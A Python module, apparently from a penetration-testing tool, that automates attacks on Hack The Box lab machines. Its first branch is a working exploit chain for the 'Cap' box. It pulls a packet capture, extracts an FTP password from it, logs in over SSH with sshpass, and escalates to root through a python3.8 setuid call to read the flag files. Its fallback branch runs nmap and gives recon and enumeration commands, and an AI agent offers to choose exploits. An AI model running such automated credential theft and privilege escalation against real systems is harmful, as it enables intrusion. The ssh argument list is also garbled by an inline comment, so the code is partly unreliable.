import subprocess, re

def run_cap(ip: str) -> str:
    # 1. Try Cap-specific flow first (download/0 -> PASS -> ssh nathan)
    try:
        pcap = "/tmp/megido_cap_0"
        subprocess.run(["curl","-s",f"http://{ip}/download/0","-o",pcap], timeout=15)
        out = subprocess.run(["strings", pcap], capture_output=True, text=True, timeout=10).stdout
        m = re.search(r"PASS\s+(\S+)", out)
        if m:
            pw = m.group(1)
            ssh = subprocess.run(["sshpass","-p",pw,"ssh","-o","StrictHostKeyChecking=no","-o","ConnectTimeout=10",f"nathan@{ip}"  # Cap-only: user from Cap machine, not generic,
                'cat ~/user.txt; echo "---ROOT---"; /usr/bin/python3.8 -c "import os; os.setuid(0); os.system(\\"cat /root/root.txt\\")"'],
                capture_output=True, text=True, timeout=30)
            return f"CAP HTB {ip}\nPassword: {pw}\n{ssh.stdout}\n{ssh.stderr}"
    except Exception as e:
        pass

    # 2. NOT Cap - Generic HTB Agent for ANY 10.129.x.x machine
    out = []
    out.append(f"🧪 HTB Lab {ip} - Not Cap (no PASS in /download/0). Running generic HTB agent...")
    # Agent plan from books+videos
    try:
        from .agent import MegidoAgent
        agent = MegidoAgent()
        out.append(agent.run(ip, f"pentest {ip} HTB lab generic"))
    except Exception as e:
        out.append(f"Agent error: {e}")
    # Real nmap
    try:
        r = subprocess.run(["nmap","-sV","-sC","-T4","--top-ports","1000", ip],
                           capture_output=True, text=True, timeout=120)
        txt = (r.stdout + r.stderr)[:6000]
        out.append("\n=== NMAP ===\n" + txt)
        ports = re.findall(r"(\d+)/tcp\s+open\s+(\S+)", txt)
        if ports:
            out.append(f"\n=== NEXT STEP ===\nOpen: {ports}")
            for port, svc in ports:
                if port in ["21"]:
                    out.append(f"Port 21 FTP: Try anonymous login: ftp {ip} -> user anonymous")
                if port in ["80","443","8080","8000"]:
                    out.append(f"Port {port} WEB: gobuster dir -u http://{ip} -w /usr/share/wordlists/dirb/common.txt + check page source")
                if port in ["22"]:
                    out.append(f"Port 22 SSH: Check version above, NO brute force. Look for creds in web / other services first.")
                if port in ["445","139"]:
                    out.append(f"Port {port} SMB: smbclient -L //{ip}/ -N")
                if port in ["3306","5432","6379","27017"]:
                    out.append(f"Port {port} DB {svc}: Check if anonymous / default creds, don't dump.")
            out.append("\nPaste nmap output back if you want me to pick the next exact exploit from books.")
        else:
            out.append("\nNo open ports - Is machine running? Is HTB VPN connected? Try: ping -c 1 " + ip)
    except Exception as e:
        out.append(f"Nmap error: {e}")
    return "\n".join(out)
